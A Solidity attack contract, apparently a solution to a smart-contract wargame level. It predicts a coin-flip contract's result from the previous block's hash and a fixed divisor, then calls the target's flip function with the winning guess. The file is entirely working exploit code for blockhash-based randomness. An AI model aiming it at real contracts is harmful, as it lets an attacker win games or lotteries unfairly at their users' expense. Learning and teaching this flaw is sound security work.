// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
import "./ICoinFlip.sol";

contract CoinFlipHacker {
    uint256 public consecutiveWins;
    uint256 lastHash;
    uint256 constant FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;
    address coinFlipContract = 0xabe011e235f0af4bfbEbCbefEABFe0b9AA3eAece;
    ICoinFlip public target;

    constructor() {
        consecutiveWins = 0;
        target = ICoinFlip(coinFlipContract);
    }

    function flipThenGuess() public returns (bool) {
        uint256 blockValue = uint256(blockhash(block.number - 1));

        require(lastHash != blockValue, "Same block guess detected");
        lastHash = blockValue;

        bool side = (blockValue / FACTOR) == 1;
        return target.flip(side);
    }

    
    function debug() public view returns (uint256 blockValue, bool side, uint256 blockNumber) {
        blockValue = uint256(blockhash(block.number - 1));
        side = (blockValue / FACTOR) == 1;
        blockNumber = block.number;
    }
}
